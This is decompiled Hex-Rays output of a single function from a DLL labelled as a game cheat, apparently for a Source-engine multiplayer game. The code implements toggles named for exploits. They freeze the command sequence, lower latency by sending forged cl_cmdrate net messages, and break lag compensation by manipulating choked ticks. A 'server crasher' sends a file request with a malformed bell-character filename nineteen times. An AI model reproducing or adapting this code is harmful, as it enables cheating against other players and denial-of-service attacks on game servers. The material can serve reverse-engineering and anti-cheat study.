// RVA 0x2f9d60  size 3752 B  kind function
// class -
// symbol sub_1E5DCEF9D60  category cheat
// body is Hex-Rays output, unmodified: 002f9d60.c
// RVA 0x2F9D60  EA 0x1E5DCEF9D60  size 3752
// name sub_1E5DCEF9D60
// engine ida-pro-9.3 / hexrays
// image bootstrap-b1.dll sha256 0c24f933a1ff93e7b12cb24ddfc1c8d6bb7b6ce6b6ac60031ebc65e5847b6d1e

__int64 sub_1E5DCEF9D60()
{
  unsigned int v0; // eax
  __int64 v1; // r15
  __int64 result; // rax
  _DWORD *v3; // r14
  bool v4; // bl
  int v5; // r12d
  void *v6; // rcx
  float v7; // xmm7_4
  __int64 v8; // rax
  int v9; // xmm0_4
  float v10; // xmm2_4
  int v11; // xmm3_4
  __int64 v12; // xmm6_8
  int v13; // ebx
  __int64 v14; // rax
  void *v15; // rcx
  int v16; // edi
  char v17; // bl
  void *v18; // rcx
  int v19; // r13d
  void *v20; // rcx
  int v21; // ecx
  int *v22; // rbx
  int v23; // r11d
  int v24; // r10d
  const char *v25; // rsi
  const char *v26; // r12
  int v27; // edx
  int *v28; // rbx
  int v29; // r11d
  int v30; // r10d
  char *v31; // rax
  char *v32; // rdi
  __int64 v33; // r8
  _BYTE *v34; // rbx
  int v35; // edx
  void *v36; // rcx
  const char *v37; // rsi
  const char *v38; // rbx
  int v39; // edx
  char *v40; // rax
  char *v41; // rdi
  _BYTE *v42; // rbx
  int v43; // edx
  __int64 v44; // r8
  bool v45; // bl
  void *v46; // rcx
  int v47; // esi
  __int64 v48; // rax
  float v49; // xmm6_4
  __int64 v50; // rcx
  char v51; // bl
  int v52; // edi
  float v53; // xmm6_4
  double v54; // xmm0_8
  int v55; // ebx
  int v56; // edi
  void *v57; // rcx
  int *v58; // rcx
  int *v59; // rax
  char v60; // bl
  void *v61; // rcx
  int v62; // ebx
  void *v63; // rcx
  __int64 v64; // rbx
  __int64 v65; // rax
  __int128 v66; // [rsp+38h] [rbp-D0h] BYREF
  __m128i v67; // [rsp+48h] [rbp-C0h]
  __int64 (__fastcall **v68)(); // [rsp+58h] [rbp-B0h] BYREF
  __int64 v69; // [rsp+60h] [rbp-A8h]
  __int64 v70; // [rsp+68h] [rbp-A0h]
  _BYTE *v71; // [rsp+78h] [rbp-90h] BYREF
  int v72; // [rsp+80h] [rbp-88h]
  __int64 v73; // [rsp+84h] [rbp-84h]
  __int16 v74; // [rsp+8Ch] [rbp-7Ch]
  __int64 v75; // [rsp+90h] [rbp-78h]
  int v76; // [rsp+98h] [rbp-70h]
  __int128 v77; // [rsp+A8h] [rbp-60h] BYREF
  __m128i v78; // [rsp+B8h] [rbp-50h]
  _BYTE v79[16]; // [rsp+C8h] [rbp-40h] BYREF
  __int64 v80; // [rsp+D8h] [rbp-30h] BYREF
  __int128 v81; // [rsp+E8h] [rbp-20h] BYREF
  __m128i si128; // [rsp+F8h] [rbp-10h]
  _BYTE v83[1056]; // [rsp+108h] [rbp+0h] BYREF
  int v84; // [rsp+568h] [rbp+460h] BYREF
  int v85; // [rsp+570h] [rbp+468h] BYREF
  int v86; // [rsp+578h] [rbp+470h] BYREF

  v84 = 0;
  v0 = (*(__int64 (__fastcall **)(__int64))(*(_QWORD *)qword_1E5DD3EA8A8 + 96LL))(qword_1E5DD3EA8A8);
  v1 = (*(__int64 (__fastcall **)(__int64, _QWORD))(*(_QWORD *)qword_1E5DD3EA8A0 + 24LL))(qword_1E5DD3EA8A0, v0);
  result = (*(__int64 (__fastcall **)(__int64))(*(_QWORD *)qword_1E5DD3EA8A8 + 576LL))(qword_1E5DD3EA8A8);
  v3 = (_DWORD *)result;
  if ( !result || !v1 )
  {
    dword_1E5DD2FA188 = -1;
    return result;
  }
  v81 = 0;
  *(_QWORD *)&v81 = operator_new(0x20u);
  si128 = _mm_load_si128((const __m128i *)&xmmword_1E5DD2839C0);
  strcpy((char *)v81, "exploits_seq_freeze");
  v84 = 1;
  v4 = false;
  if ( *(_BYTE *)(*(_QWORD *)sub_1E5DCC10600((__int64)&qword_1E5DD76E200, (__int64)v79, &v81) + 48LL) )
  {
    v66 = 0;
    *(_QWORD *)&v66 = operator_new(0x20u);
    v67.m128i_i64[0] = 23;
    v67.m128i_i64[1] = 31;
    strcpy((char *)v66, "exploits_seq_freeze_key");
    if ( sub_1E5DCC065E0(&v66, 0) )
      v4 = true;
  }
  v5 = 0;
  v84 = 0;
  if ( si128.m128i_i64[1] > 0xFuLL )
  {
    v6 = (void *)v81;
    if ( (unsigned __int64)(si128.m128i_i64[1] + 1) >= 0x1000 )
    {
      v6 = *(void **)(v81 - 8);
      if ( (unsigned __int64)(v81 - (_QWORD)v6 - 8) > 0x1F )
        invalid_parameter_noinfo_noreturn();
    }
    operator_delete(v6);
  }
  si128 = _mm_load_si128((const __m128i *)&xmmword_1E5DD283890);
  LOBYTE(v81) = 0;
  v7 = 0.0;
  if ( v4 )
  {
    if ( dword_1E5DD77F2D0 > *(_DWORD *)(*((_QWORD *)NtCurrentTeb()->ThreadLocalStoragePointer + (unsigned int)TlsIndex)
                                       + 16LL) )
    {
      sub_1E5DD09BE68(&dword_1E5DD77F2D0);
      if ( dword_1E5DD77F2D0 == -1 )
      {
        v65 = LookupNetvarOffset(v1, (__int64)"m_vecOrigin");
        if ( v65 )
        {
          qword_1E5DD77F2D8 = *(_QWORD *)(v65 + v1);
          dword_1E5DD77F2E0 = *(_DWORD *)(v65 + v1 + 8);
        }
        else
        {
          qword_1E5DD77F2D8 = 0;
          dword_1E5DD77F2E0 = 0;
        }
        sub_1E5DD09BDFC(&dword_1E5DD77F2D0);
      }
    }
    v8 = LookupNetvarOffset(v1, (__int64)"m_vecOrigin");
    if ( v8 )
    {
      v11 = *(_DWORD *)(v8 + v1 + 8);
      v10 = _mm_shuffle_ps((__m128)*(unsigned __int64 *)(v8 + v1), (__m128)*(unsigned __int64 *)(v8 + v1), 85).m128_f32[0];
      v80 = *(_QWORD *)(v8 + v1);
      v9 = v80;
    }
    else
    {
      v9 = 0;
      v10 = 0.0;
      v11 = 0;
    }
    LODWORD(qword_1E5DD77F2D8) = v9;
    *((float *)&qword_1E5DD77F2D8 + 1) = v10;
    dword_1E5DD77F2E0 = v11;
    if ( dword_1E5DD76C864 != v3[3] )
    {
      v12 = qword_1E5DD77F2D8;
      v13 = dword_1E5DD77F2E0;
      v14 = LookupNetvarOffset(v1, (__int64)"m_vecOrigin");
      if ( v14 )
      {
        *(_QWORD *)(v14 + v1) = v12;
        *(_DWORD *)(v14 + v1 + 8) = v13;
      }
    }
    dword_1E5DD76C864 = v3[3] + 1;
    v77 = 0;
    v78 = 0;
    *(_QWORD *)&v77 = operator_new(0x20u);
    v78 = _mm_load_si128((const __m128i *)&xmmword_1E5DD283A00);
    strcpy((char *)v77, "exploits_seq_freeze_amt");
    v3[3] += *(_DWORD *)(*(_QWORD *)sub_1E5DCC10150((__int64)&qword_1E5DD76CA70, (__int64)&v80, &v77) + 48LL);
    if ( v78.m128i_i64[1] > 0xFuLL )
    {
      v15 = (void *)v77;
      if ( (unsigned __int64)(v78.m128i_i64[1] + 1) >= 0x1000 )
      {
        v15 = *(void **)(v77 - 8);
        if ( (unsigned __int64)(v77 - (_QWORD)v15 - 8) > 0x1F )
          invalid_parameter_noinfo_noreturn();
      }
      operator_delete(v15);
    }
    v78 = _mm_load_si128((const __m128i *)&xmmword_1E5DD283890);
    LOBYTE(v77) = 0;
  }
  if ( !qword_1E5DD76C858 )
  {
    result = (*(__int64 (__fastcall **)(__int64, const char *))(*(_QWORD *)qword_1E5DD3EA888 + 136LL))(
               qword_1E5DD3EA888,
               "cl_cmdrate");
    qword_1E5DD76C858 = result;
    return result;
  }
  v16 = *(_DWORD *)(qword_1E5DD76C858 + 88) ^ qword_1E5DD76C858;
  v66 = 0;
  v67 = 0;
  *(_QWORD *)&v66 = operator_new(0x20u);
  v67 = _mm_load_si128((const __m128i *)&xmmword_1E5DD2839C0);
  strcpy((char *)v66, "misc_reduce_latency");
  v17 = *(_BYTE *)(*(_QWORD *)sub_1E5DCC10600((__int64)&qword_1E5DD76E200, (__int64)v79, &v66) + 48LL);
  if ( v67.m128i_i64[1] > 0xFuLL )
  {
    v18 = (void *)v66;
    if ( (unsigned __int64)(v67.m128i_i64[1] + 1) >= 0x1000 )
    {
      v18 = *(void **)(v66 - 8);
      if ( (unsigned __int64)(v66 - (_QWORD)v18 - 8) > 0x1F )
        invalid_parameter_noinfo_noreturn();
    }
    operator_delete(v18);
  }
  if ( !v17 )
  {
    if ( byte_1E5DD76C854 && dword_1E5DD2FA188 != v16 )
    {
      dword_1E5DD2FA188 = v16;
      LOBYTE(v69) = 1;
      v70 = 0;
      v68 = NetMessageWriteable::vtable;
      v74 = 256;
      v75 = 0;
      v76 = 5;
      v71 = v83;
      v72 = 1024;
      v73 = 0x2000;
      AppendBitField((__int64)&v71, 5, 6u);
      AppendBitField((__int64)&v71, 1, 8u);
      v37 = "cl_cmdrate";
      do
      {
        v38 = v37;
        v39 = *v37++;
        AppendBitField((__int64)&v71, v39, 8u);
      }
      while ( *v38 );
      v40 = (char *)sub_1E5DCC17160(&v66, v16);
      v41 = v40;
      if ( *((_QWORD *)v40 + 3) > 0xFu )
        v41 = *(char **)v40;
      if ( v41 )
      {
        do
        {
          v42 = v41;
          v43 = *v41++;
          AppendBitField((__int64)&v71, v43, 8u);
        }
        while ( *v42 );
      }
      else
      {
        AppendBitField((__int64)&v71, 0, 8u);
      }
      std::string::_Tidy_deallocate((__int64)&v66);
      LOBYTE(v44) = 1;
      (*(void (__fastcall **)(_DWORD *, __int64 (__fastcall ***)(), __int64, _QWORD))(*(_QWORD *)v3 + 320LL))(
        v3,
        &v68,
        v44,
        0);
      byte_1E5DD76C854 = 0;
    }
    goto LABEL_62;
  }
  byte_1E5DD76C854 = 1;
  v66 = 0;
  v67 = 0;
  *(_QWORD *)&v66 = operator_new(0x20u);
  v67 = _mm_load_si128((const __m128i *)&xmmword_1E5DD283A00);
  strcpy((char *)v66, "misc_reduce_latency_amt");
  result = sub_1E5DCC10150((__int64)&qword_1E5DD76CA70, (__int64)v79, &v66);
  v19 = *(_DWORD *)(*(_QWORD *)result + 48LL);
  if ( v67.m128i_i64[1] > 0xFuLL )
  {
    v20 = (void *)v66;
    if ( (unsigned __int64)(v67.m128i_i64[1] + 1) >= 0x1000 )
    {
      v20 = *(void **)(v66 - 8);
      if ( (unsigned __int64)(v66 - (_QWORD)v20 - 8) > 0x1F )
        invalid_parameter_noinfo_noreturn();
    }
    result = operator_delete(v20);
  }
  if ( v19 != dword_1E5DD2FA188 )
  {
    dword_1E5DD2FA188 = v19;
    LOBYTE(v69) = 1;
    v70 = 0;
    v68 = NetMessageWriteable::vtable;
    v74 = 256;
    v75 = 0;
    v76 = 5;
    v71 = v83;
    v72 = 1024;
    v73 = 0x2000;
    AppendBitField((__int64)&v71, 5, 6u);
    v21 = HIDWORD(v73);
    if ( (unsigned int)(v73 - HIDWORD(v73)) >= 8 )
    {
      HIDWORD(v73) += 8;
      v22 = (int *)&v71[4 * (v21 >> 5)];
      v23 = __ROL4__(1, v21 & 0x1F);
      v24 = *v22;
      v22[(0x7Fu >> (31 - (v21 & 0x1F))) & 1] ^= (0x7Fu >> (31 - (v21 & 0x1F)))
                                               & (v23
                                                ^ v22[(0x7Fu >> (31 - (v21 & 0x1F))) & 1]);
      *v22 = v24 ^ (255 << (v21 & 0x1F)) & (v23 ^ v24);
      v21 = HIDWORD(v73);
    }
    v25 = "cl_cmdrate";
    do
    {
      v26 = v25;
      v27 = *v25++;
      if ( (unsigned int)(v73 - v21) >= 8 )
      {
        HIDWORD(v73) = v21 + 8;
        v28 = (int *)&v71[4 * (v21 >> 5)];
        v29 = __ROL4__(v27, v21 & 0x1F);
        v30 = *v28;
        v28[(0x7Fu >> (31 - (v21 & 0x1F))) & 1] ^= (0x7Fu >> (31 - (v21 & 0x1F)))
                                                 & (v28[(0x7Fu >> (31 - (v21 & 0x1F))) & 1]
                                                  ^ v29);
        *v28 = v30 ^ (255 << (v21 & 0x1F)) & (v29 ^ v30);
        v21 = HIDWORD(v73);
      }
    }
    while ( *v26 );
    v31 = (char *)sub_1E5DCC17160(&v66, v19);
    v32 = v31;
    if ( *((_QWORD *)v31 + 3) > 0xFu )
      v32 = *(char **)v31;
    if ( v32 )
    {
      do
      {
        v34 = v32;
        v35 = *v32++;
        AppendBitField((__int64)&v71, v35, 8u);
      }
      while ( *v34 );
    }
    else
    {
      AppendBitField((__int64)&v71, 0, 8u);
    }
    if ( v67.m128i_i64[1] > 0xFuLL )
    {
      v36 = (void *)v66;
      if ( (unsigned __int64)(v67.m128i_i64[1] + 1) >= 0x1000 )
      {
        v36 = *(void **)(v66 - 8);
        if ( (unsigned __int64)(v66 - (_QWORD)v36 - 8) > 0x1F )
          invalid_parameter_noinfo_noreturn();
      }
      operator_delete(v36);
    }
    LOBYTE(v33) = 1;
    (*(void (__fastcall **)(_DWORD *, __int64 (__fastcall ***)(), __int64, _QWORD))(*(_QWORD *)v3 + 320LL))(
      v3,
      &v68,
      v33,
      0);
    v5 = v84;
LABEL_62:
    v66 = 0;
    v67 = 0u;
    *(_QWORD *)&v66 = operator_new(0x20u);
    v67.m128i_i64[0] = 20;
    v67.m128i_i64[1] = 31;
    strcpy((char *)v66, "exploits_breaklc_key");
    v45 = false;
    if ( sub_1E5DCC065E0(&v66, 0) )
    {
      v77 = 0;
      v78 = 0;
      *(_QWORD *)&v77 = operator_new(0x20u);
      v78 = _mm_load_si128((const __m128i *)&xmmword_1E5DD283990);
      strcpy((char *)v77, "exploit_break_lc");
      v5 = 2;
      v84 = 2;
      if ( *(_BYTE *)(*(_QWORD *)sub_1E5DCC10600((__int64)&qword_1E5DD76E200, (__int64)v79, &v77) + 48LL) )
        v45 = true;
    }
    if ( (v5 & 2) != 0 )
    {
      v5 &= ~2u;
      if ( v78.m128i_i64[1] > 0xFuLL )
      {
        v46 = (void *)v77;
        if ( (unsigned __int64)(v78.m128i_i64[1] + 1) >= 0x1000 )
        {
          v46 = *(void **)(v77 - 8);
          if ( (unsigned __int64)(v77 - (_QWORD)v46 - 8) > 0x1F )
            invalid_parameter_noinfo_noreturn();
        }
        operator_delete(v46);
      }
      v78 = _mm_load_si128((const __m128i *)&xmmword_1E5DD283890);
      LOBYTE(v77) = 0;
    }
    if ( v45 )
    {
      v47 = *(_DWORD *)(qword_1E5DD3EA7E0 + 1408);
      v48 = LookupNetvarOffset(v1, (__int64)"m_vecVelocity[0]");
      if ( v48 )
      {
        v49 = _mm_shuffle_ps((__m128)*(unsigned __int64 *)(v48 + v1), (__m128)*(unsigned __int64 *)(v48 + v1), 85).m128_f32[0];
        v80 = *(_QWORD *)(v48 + v1);
        v7 = *(float *)&v80;
      }
      else
      {
        v49 = 0.0;
      }
      v51 = m_fFlags(v1);
      v52 = 0;
      v53 = (float)(v49 * v49) + (float)(v7 * v7);
      if ( v53 < 0.0 )
        v54 = sub_1E5DD1695E0(v50);
      else
        *(float *)&v54 = fsqrt(v53);
      if ( *(float *)&v54 > 72.0 )
        v52 = 4 * ((v51 & 1) == 0) + 1;
      v55 = v52 + 1;
      v66 = 0;
      v67 = 0;
      *(_QWORD *)&v66 = operator_new(0x20u);
      v67 = _mm_load_si128((const __m128i *)&xmmword_1E5DD2839F0);
      strcpy((char *)v66, "exploit_break_lc_ticks");
      v56 = *(_DWORD *)(*(_QWORD *)sub_1E5DCC10150((__int64)&qword_1E5DD76CA70, (__int64)v79, &v66) + 48LL);
      if ( v67.m128i_i64[1] > 0xFuLL )
      {
        v57 = (void *)v66;
        if ( (unsigned __int64)(v67.m128i_i64[1] + 1) >= 0x1000 )
        {
          v57 = *(void **)(v66 - 8);
          if ( (unsigned __int64)(v66 - (_QWORD)v57 - 8) > 0x1F )
            invalid_parameter_noinfo_noreturn();
        }
        operator_delete(v57);
      }
      if ( v55 > v56 )
        v55 = 0;
      v85 = v55;
      if ( v55 > v47 )
      {
        v86 = 4;
        v84 = 1;
        v58 = &v84;
        if ( v55 >= 1 )
          v58 = &v85;
        v59 = &v86;
        if ( v55 <= 4 )
          v59 = v58;
        v55 = *v59;
      }
      if ( v55 > 0 )
      {
        *(_BYTE *)qword_1E5DD3EA7E8 = 1;
        v66 = 0;
        v67 = 0;
        *(_QWORD *)&v66 = operator_new(0x20u);
        v67 = _mm_load_si128((const __m128i *)&xmmword_1E5DD2839F0);
        strcpy((char *)v66, "exploit_break_lc_ticks");
        v84 = v5 | 4;
        dword_1E5DD40A9AC = *(_DWORD *)(*(_QWORD *)sub_1E5DCC10150((__int64)&qword_1E5DD76CA70, (__int64)v79, &v66)
                                      + 48LL);
        if ( v67.m128i_i64[1] > 0xFuLL )
          sub_1E5DCC11830((__int64)&v66, (void *)v66, v67.m128i_i64[1]);
      }
    }
    v66 = 0;
    v67 = 0;
    *(_QWORD *)&v66 = operator_new(0x20u);
    v67 = _mm_load_si128((const __m128i *)&xmmword_1E5DD283A00);
    strcpy((char *)v66, "exploits_server_crasher");
    result = sub_1E5DCC10600((__int64)&qword_1E5DD76E200, (__int64)v79, &v66);
    v60 = *(_BYTE *)(*(_QWORD *)result + 48LL);
    if ( v67.m128i_i64[1] > 0xFuLL )
    {
      v61 = (void *)v66;
      if ( (unsigned __int64)(v67.m128i_i64[1] + 1) >= 0x1000 )
      {
        v61 = *(void **)(v66 - 8);
        if ( (unsigned __int64)(v66 - (_QWORD)v61 - 8) > 0x1F )
          invalid_parameter_noinfo_noreturn();
      }
      result = operator_delete(v61);
    }
    if ( v60 )
    {
      v66 = 0;
      v67 = 0;
      *(_QWORD *)&v66 = operator_new(0x20u);
      v67 = _mm_load_si128((const __m128i *)&xmmword_1E5DD283A70);
      strcpy((char *)v66, "exploits_server_crasher_method");
      result = sub_1E5DCC10150((__int64)&qword_1E5DD76CA70, (__int64)v79, &v66);
      v62 = *(_DWORD *)(*(_QWORD *)result + 48LL);
      if ( v67.m128i_i64[1] > 0xFuLL )
      {
        v63 = (void *)v66;
        if ( (unsigned __int64)(v67.m128i_i64[1] + 1) >= 0x1000 )
        {
          v63 = *(void **)(v66 - 8);
          if ( (unsigned __int64)(v66 - (_QWORD)v63 - 8) > 0x1F )
            invalid_parameter_noinfo_noreturn();
        }
        result = operator_delete(v63);
      }
      if ( v62 )
      {
        v64 = 19;
        do
        {
          result = (*(__int64 (__fastcall **)(_DWORD *, const char *, _QWORD))(*(_QWORD *)v3 + 496LL))(
                     v3,
                     "\a\a\a\a\a\a\a\a\a\a\a\a\a\a\a\a\a.txt",
                     0);
          --v64;
        }
        while ( v64 );
      }
    }
  }
  return result;
}

